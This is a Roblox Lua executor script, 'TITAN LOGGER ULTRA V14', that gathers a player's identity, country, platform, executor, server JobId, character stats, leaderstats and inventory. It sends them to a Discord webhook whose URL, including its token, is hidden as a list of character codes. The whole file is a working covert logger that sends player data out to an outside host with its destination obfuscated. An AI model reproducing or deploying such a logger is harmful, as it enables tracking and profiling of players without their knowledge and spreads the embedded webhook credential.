-- TITAN LOGGER ULTRA V14 - WEBHOOK EM NÚMEROS

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local Stats = game:GetService("Stats")
local MarketplaceService = game:GetService("MarketplaceService")
local LocalizationService = game:GetService("LocalizationService")
local UIS = game:GetService("UserInputService")

local player = Players.LocalPlayer
local character = player.Character or player.CharacterAdded:Wait()

-- webhook
local nums = {
104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,
47,49,52,55,50,51,49,55,49,54,48,54,57,54,51,49,54,50,57,47,107,73,65,80,81,74,101,112,66,71,119,78,95,52,70,45,68,70,88,107,104,50,52,84,113,45,80,50,120,85,106,115,87,48,83,117,77,114,50,79,113,116,122,103,67,75,57,81,53,81,119,115,66,109,48,115,66,120,71,115,84,45,108,117,55,106,98,95,51,66
}

local WEBHOOK = ""
for _,n in ipairs(nums) do
    WEBHOOK = WEBHOOK .. string.char(n)
end

-- executor
local executor = identifyexecutor and identifyexecutor() or getexecutorname and getexecutorname() or "Unknown"

-- país
local country = "Unknown"
pcall(function()
    country = LocalizationService:GetCountryRegionForPlayerAsync(player)
end)

-- ping
local ping = "Unknown"
pcall(function()
    ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue())
end)

-- plataforma
local platform = "PC"
if UIS.TouchEnabled then
    platform = "Mobile"
elseif UIS.GamepadEnabled then
    platform = "Console"
end

-- avatar grande
local avatar = "https://www.roblox.com/headshot-thumbnail/image?userId="..player.UserId.."&width=420&height=420&format=png"

-- jogo info
local gameName = "Unknown"
pcall(function()
    gameName = MarketplaceService:GetProductInfo(game.PlaceId).Name
end)

-- humanoid
local humanoid = character:FindFirstChildOfClass("Humanoid")
local health = humanoid and math.floor(humanoid.Health) or "Unknown"
local maxHealth = humanoid and math.floor(humanoid.MaxHealth) or "Unknown"
local walkspeed = humanoid and humanoid.WalkSpeed or "Unknown"
local jumppower = humanoid and humanoid.JumpPower or "Unknown"

-- inventário
local items = {}
pcall(function()
    for _,v in pairs(player.Backpack:GetChildren()) do
        table.insert(items, v.Name)
    end
    for _,v in pairs(character:GetChildren()) do
        if v:IsA("Tool") then
            table.insert(items,"[EQUIPPED] "..v.Name)
        end
    end
end)

local inventory = #items > 0 and table.concat(items,"\n") or "Empty"

-- leaderstats
local leaderstatsText = "None"
pcall(function()
    local ls = player:FindFirstChild("leaderstats")
    if ls then
        local temp = {}
        for _,v in pairs(ls:GetChildren()) do
            table.insert(temp, v.Name..": "..tostring(v.Value))
        end
        leaderstatsText = table.concat(temp,"\n")
    end
end)

-- hora
local time = os.date("%d/%m/%Y %H:%M:%S")

-- players no servidor
local playersCount = #Players:GetPlayers()

-- embed ultra completo
local data = {
    ["content"] = "🚨 PLAYER EXECUTOU LOGGER 🚨",
    ["embeds"] = {{
        ["title"] = "👁️ TITAN LOGGER ULTRA V14",
        ["description"] = "👤 Name: "..player.Name.."\n🪪 Display: "..player.DisplayName.."\n🆔 UserId: "..player.UserId,
        ["thumbnail"] = {["url"] = avatar},
        ["image"] = {["url"] = avatar},
        ["color"] = 16711680,
        ["fields"] = {
            {
                ["name"] = "🌎 Device Info",
                ["value"] = "Country: "..country.."\nPlatform: "..platform.."\nExecutor: "..executor.."\nPing: "..ping.." ms",
                ["inline"] = false
            },
            {
                ["name"] = "🎮 Game Info",
                ["value"] = "Game: "..gameName.."\nPlaceId: "..game.PlaceId.."\nJobId: "..game.JobId.."\nPlayers: "..playersCount,
                ["inline"] = false
            },
            {
                ["name"] = "❤️ Character",
                ["value"] = "Health: "..health.."/"..maxHealth.."\nWalkSpeed: "..walkspeed.."\nJumpPower: "..jumppower,
                ["inline"] = false
            },
            {
                ["name"] = "💰 Leaderstats",
                ["value"] = leaderstatsText,
                ["inline"] = false
            },
            {
                ["name"] = "🎒 Inventory",
                ["value"] = "```"..inventory.."```",
                ["inline"] = false
            },
            {
                ["name"] = "🕒 Execution Time",
                ["value"] = time,
                ["inline"] = false
            }
        }
    }}
}

-- enviar
pcall(function()
    HttpService:PostAsync(WEBHOOK, HttpService:JSONEncode(data), Enum.HttpContentType.ApplicationJson)
end)

print("LOGGER ULTRA V14 ENVIADO ✅")
